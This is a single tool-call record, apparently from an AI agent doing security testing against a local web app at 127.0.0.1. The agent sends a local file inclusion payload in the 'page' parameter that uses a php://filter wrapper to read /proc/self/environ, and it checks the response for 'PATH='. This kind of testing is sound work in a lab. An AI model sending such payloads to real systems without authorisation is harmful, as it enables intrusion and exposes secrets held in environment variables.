# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~2s,检查?page=参数是否触发文件包含","directly_call_identifier":"lfi_param_page_filter","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"keyword":"PATH=","method":"GET","query-params":"page=php://filter/convert.base64-encode/resource=/proc/self/environ","show-request":"yes","timeout":10,"url":"http://127.0.0.1:32814/index.php"}}
```

